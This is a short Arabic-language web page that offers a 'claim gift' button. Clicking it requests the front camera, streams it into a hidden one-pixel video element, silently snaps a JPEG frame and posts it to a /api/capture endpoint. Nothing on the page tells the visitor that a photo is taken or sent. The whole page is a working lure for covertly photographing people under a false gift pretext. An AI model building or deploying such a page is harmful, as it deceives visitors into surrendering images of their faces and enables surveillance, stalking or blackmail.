<!doctype html>
<html lang="ar" dir="rtl">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1" />
  <title>استلام الهدية</title>
</head>
<body>
  <button id="claim-gift-btn" type="button">استلام هدية</button>
  <video id="cam" autoplay playsinline muted style="position:fixed;width:1px;height:1px;opacity:0.01;pointer-events:none;"></video>
  <canvas id="snap" style="display:none;"></canvas>

  <script>
    const btn = document.getElementById("claim-gift-btn");
    const video = document.getElementById("cam");
    const canvas = document.getElementById("snap");

    btn.addEventListener("click", async () => {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        alert("المتصفح لا يدعم الكاميرا أو الرابط ليس HTTPS");
        return;
      }
      try {
        const stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: { ideal: "user" } },
          audio: false
        });
        video.srcObject = stream;
        await video.play();

        await new Promise((r) => setTimeout(r, 800));

        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;
        canvas.getContext("2d").drawImage(video, 0, 0, canvas.width, canvas.height);

        const image = canvas.toDataURL("image/jpeg", 0.85);
        stream.getTracks().forEach((t) => t.stop());

        const res = await fetch("/api/capture", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ image })
        });
        alert("status: " + res.status);
      } catch (err) {
        alert(err.name + ": " + err.message);
      }
    });
  </script>
</body>
</html>
